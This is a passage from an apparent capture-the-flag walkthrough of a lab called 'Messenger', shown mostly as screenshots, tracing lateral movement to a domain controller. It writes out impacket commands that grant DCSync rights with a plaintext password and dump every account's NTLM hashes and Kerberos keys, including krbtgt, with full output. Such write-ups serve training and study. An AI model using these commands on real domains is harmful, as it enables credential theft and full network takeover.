![Exfiltrating SAM and SYSTEM file via 2 methods - Messenger walkthrough, screenshot 47](image-46.png){: width="934" height="217" }

2. via smbclient

![Exfiltrating SAM and SYSTEM file via 2 methods - Messenger walkthrough, screenshot 48](image-47.png){: width="855" height="461" }

![Exfiltrating SAM and SYSTEM file via 2 methods - Messenger walkthrough, screenshot 49](image-48.png){: width="963" height="235" }

![Exfiltrating SAM and SYSTEM file via 2 methods - Messenger walkthrough, screenshot 50](image-49.png){: width="949" height="168" }

![Exfiltrating SAM and SYSTEM file via 2 methods - Messenger walkthrough, screenshot 51](image-50.png){: width="906" height="367" }

## Impacket-Secretdump to get Administrator hashes.

![Impacket-Secretdump to get Administrator hashes - Messenger walkthrough, screenshot 52](image-51.png){: width="897" height="253" }
## Shell as Moeka

On FILESRV01

![Shell as Moeka - Messenger walkthrough, screenshot 53](image-52.png){: width="947" height="743" }

![Shell as Moeka - Messenger walkthrough, screenshot 54](image-53.png){: width="943" height="577" }

On MSGSRV01

![Shell as Moeka - Messenger walkthrough, screenshot 55](image-54.png){: width="956" height="643" }

Got Winrm access

![Shell as Moeka - Messenger walkthrough, screenshot 56](image-55.png){: width="954" height="443" }

![Shell as Moeka - Messenger walkthrough, screenshot 57](image-56.png){: width="961" height="284" }
### Privilege Escalation

![Privilege Escalation - Messenger walkthrough, screenshot 58](image-57.png){: width="961" height="426" }

Exporting PrivescCheck to the MSGSRV01

![Privilege Escalation - Messenger walkthrough, screenshot 59](image-58.png){: width="827" height="185" }

Initiated Privesccheck on MSGSRV01

![Privilege Escalation - Messenger walkthrough, screenshot 60](image-59.png){: width="753" height="449" }

Didn't work, but found something

![Privilege Escalation - Messenger walkthrough, screenshot 61](image-60.png){: width="927" height="466" }

![Privilege Escalation - Messenger walkthrough, screenshot 62](image-61.png){: width="748" height="171" }

Fuzzing via nxc

SMB

![Privilege Escalation - Messenger walkthrough, screenshot 63](image-62.png){: width="944" height="165" }

![Privilege Escalation - Messenger walkthrough, screenshot 64](image-63.png){: width="929" height="262" }

![Privilege Escalation - Messenger walkthrough, screenshot 65](image-64.png){: width="951" height="161" }

![Privilege Escalation - Messenger walkthrough, screenshot 66](image-65.png){: width="948" height="143" }

Winrm

![Privilege Escalation - Messenger walkthrough, screenshot 67](image-66.png){: width="947" height="190" }

Ok now we have everything now, so nothing adds up anything its just a loop.

What to do? Let's try the classic netstat -ano
### Output Messenger Server

![Output Messenger Server - Messenger walkthrough, screenshot 68](image-67.png){: width="813" height="234" }

Ok this also didn't help. But we saw an `Output Messenger Server` file in Program Files. Let's access it.

![Output Messenger Server - Messenger walkthrough, screenshot 69](image-68.png){: width="960" height="229" }

Ok so we cannot access this file as well. Good Good.

Let's search what `Output Messenger Server` is by a simple google search.

![Output Messenger Server - Messenger walkthrough, screenshot 70](image-69.png){: width="1920" height="619" }

Ok so **Output Messenger Server** is a self-hosted, on-premises workplace chat and collaboration server developed by Srimax Software System.

Let's see the how it is installed, and which port does it use.

![Output Messenger Server - Messenger walkthrough, screenshot 71](image-70.png){: width="1920" height="690" }

Lets check if 14121 is in netstat output or not.

![Output Messenger Server - Messenger walkthrough, screenshot 72](image-71.png){: width="740" height="297" }

This is not visible in our Nmap port scanning means we need to perform Port forwarding.

> [!NOTE] Local Port Forwarding via Ligolo
> [Hacking Articles Port Forwarding](https://www.hackingarticles.in/a-detailed-guide-on-ligolo-ng/)

![Output Messenger Server - Messenger walkthrough, screenshot 73](image-72.png){: width="957" height="305" }

![Output Messenger Server - Messenger walkthrough, screenshot 74](image-73.png){: width="949" height="472" }

![Output Messenger Server - Messenger walkthrough, screenshot 75](image-74.png){: width="1206" height="489" }

![Output Messenger Server - Messenger walkthrough, screenshot 76](image-75.png){: width="783" height="283" }

![Output Messenger Server - Messenger walkthrough, screenshot 77](image-76.png){: width="1920" height="607" }

![Output Messenger Server - Messenger walkthrough, screenshot 78](image-77.png){: width="1920" height="599" }

and moeka creds worked

![Output Messenger Server - Messenger walkthrough, screenshot 79](image-78.png){: width="649" height="97" }

![Output Messenger Server - Messenger walkthrough, screenshot 80](image-79.png){: width="1920" height="540" }

Here we found Braun credentials.

![Output Messenger Server - Messenger walkthrough, screenshot 81](image-80.png){: width="1920" height="913" }

Now with the updated creds lets do fuzzing via nxc

![Output Messenger Server - Messenger walkthrough, screenshot 82](image-81.png){: width="1504" height="602" }

![Output Messenger Server - Messenger walkthrough, screenshot 83](image-82.png){: width="1169" height="174" }

![Output Messenger Server - Messenger walkthrough, screenshot 84](image-83.png){: width="959" height="624" }

![Output Messenger Server - Messenger walkthrough, screenshot 85](image-84.png){: width="1584" height="719" }

## DCSync Attack

surprisingly `braun` has `WriteDacl` access over DC.

```
impacket-dacledit \
-action read \
-target-dn 'DC=sern,DC=local' \
'sern.local/braun:ILov3CRTBr4unTube!' \
-dc-ip 10.0.22.101
```

```
impacket-dacledit -action write -rights 'DCSync' -principal 'braun' -target-dn 'DC=SERN,DC=LOCAL' 'sern.local'/'braun':'ILov3CRTBr4unTube!'
```

![DCSync Attack - Messenger walkthrough, screenshot 86](image-85.png){: width="959" height="208" }

```
impacket-secretsdump sern.local/braun:'ILov3CRTBr4unTube!'@DC01.sern.local
```

![DCSync Attack - Messenger walkthrough, screenshot 87](image-86.png){: width="958" height="310" }

```
──(root㉿kali)-[/home/kali/HackingPlatforms/hacksmart/Messenger]
└─# impacket-secretsdump sern.local/braun:'ILov3CRTBr4unTube!'@DC01.sern.local
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9fff01c23d9f670194854a646b6eb554:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6bc2422007bdea14c2d4fdccbd62ea5b:::
sern.local\kyoma:1103:aad3b435b51404eeaad3b435b51404ee:8cbaf9ac7a9ff0a444d5650fca28fb19:::
sern.local\nae:1104:aad3b435b51404eeaad3b435b51404ee:52abaae6616d01cb734374b629a5d300:::
sern.local\moeka:1105:aad3b435b51404eeaad3b435b51404ee:3db7b1172736f9269dc00118e536a07b:::
sern.local\braun:1108:aad3b435b51404eeaad3b435b51404ee:6b1ee8251afba38f7f229790208d5df3:::
sern.local\svc_backup:1109:aad3b435b51404eeaad3b435b51404ee:657cb4636d414ea736a7c60347d6401f:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:6eda2dfb23f5a36faee907ddb1754c9f:::
FILESRV01$:1111:aad3b435b51404eeaad3b435b51404ee:88b21d2ac0390126b444a7bf4ead36e5:::
MSGSRV01$:1112:aad3b435b51404eeaad3b435b51404ee:d07830ffe812581b9e2fd8cdc64ad51c:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:73c1fef68b5df810d73eed615d3ec8caaca0e3c98c0bf42e68c3239760a66fbe
Administrator:aes128-cts-hmac-sha1-96:8ba6ede35f2f078e7773251fa647e451
Administrator:des-cbc-md5:0216730d02da46ea
krbtgt:aes256-cts-hmac-sha1-96:dd27975348252878b2313df5613c55596e45aeea562741fdfa70069803138056
krbtgt:aes128-cts-hmac-sha1-96:b3fff0a590664b31e11e703771de8ee5
krbtgt:des-cbc-md5:f4f1cb2ad3492525
sern.local\kyoma:aes256-cts-hmac-sha1-96:f4738b8b1b6fe82474e9f382cbb1934bfc88f68862a6267cd28417b5ae00bba1
sern.local\kyoma:aes128-cts-hmac-sha1-96:4c4bfe77f663e4b2e823119fc7c8c705
sern.local\kyoma:des-cbc-md5:2a3461cdc152ab51
sern.local\nae:aes256-cts-hmac-sha1-96:17d463419406314bfea63e142d4ecb2d123225bd946c72c267b95bb6ad286133
sern.local\nae:aes128-cts-hmac-sha1-96:7cbda35c7536d8a10c9da8585a8e48a6
sern.local\nae:des-cbc-md5:d376a1730db61592
sern.local\moeka:aes256-cts-hmac-sha1-96:ad7612d345a738b8a5b26f3d33e7a9c2de4572559242d3c8e5949334b69a4414
sern.local\moeka:aes128-cts-hmac-sha1-96:fb2acc9f9d5efcd42befc74afd8f8017
sern.local\moeka:des-cbc-md5:38c78915fd920431
sern.local\braun:aes256-cts-hmac-sha1-96:d3e81050000827dbde67ae351020736f44f239aee6e4c6b5a1c7209eb92dcb7d
sern.local\braun:aes128-cts-hmac-sha1-96:dcde5b0c0f35ce33f8fcc3d05c7e7138
sern.local\braun:des-cbc-md5:04d6624354457346
sern.local\svc_backup:aes256-cts-hmac-sha1-96:95234701b05dce881c28924121b6c3a6ae1b097287ded567dcf97c0b3b97135d
sern.local\svc_backup:aes128-cts-hmac-sha1-96:16024cb23f48f27cda3c9d2d20369685
sern.local\svc_backup:des-cbc-md5:68cb5ef408e35b6e
DC01$:aes256-cts-hmac-sha1-96:7a77e80528c71b682b8088283432e0b1d65d23a3c825b17d0ecaf6bca4c5dc5c
DC01$:aes128-cts-hmac-sha1-96:3cd4073870a33826245bc8da86ef2668
DC01$:des-cbc-md5:02aed6e383c2cd4f
FILESRV01$:aes256-cts-hmac-sha1-96:feb6d8cdbd19a397427289b71a8a42a8c4e12feb8f15a3add7e702c9580fded1
FILESRV01$:aes128-cts-hmac-sha1-96:22a704a9d3489f4072bd422b2b5a0b12
FILESRV01$:des-cbc-md5:d507ad0bfe570ec4
MSGSRV01$:aes256-cts-hmac-sha1-96:1c421fd81672bfed945130cd3e1b62c89df0560db293326f6103f800e2b45747
MSGSRV01$:aes128-cts-hmac-sha1-96:87203ccce0c9959001561982a1fd8650
MSGSRV01$:des-cbc-md5:52fd6efbadc7ec2a
[*] Cleaning up... 

```

Shell as Administrator on DC

![DCSync Attack - Messenger walkthrough, screenshot 88](image-87.png){: width="949" height="320" }

![DCSync Attack - Messenger walkthrough, screenshot 89](image-88.png){: width="847" height="323" }
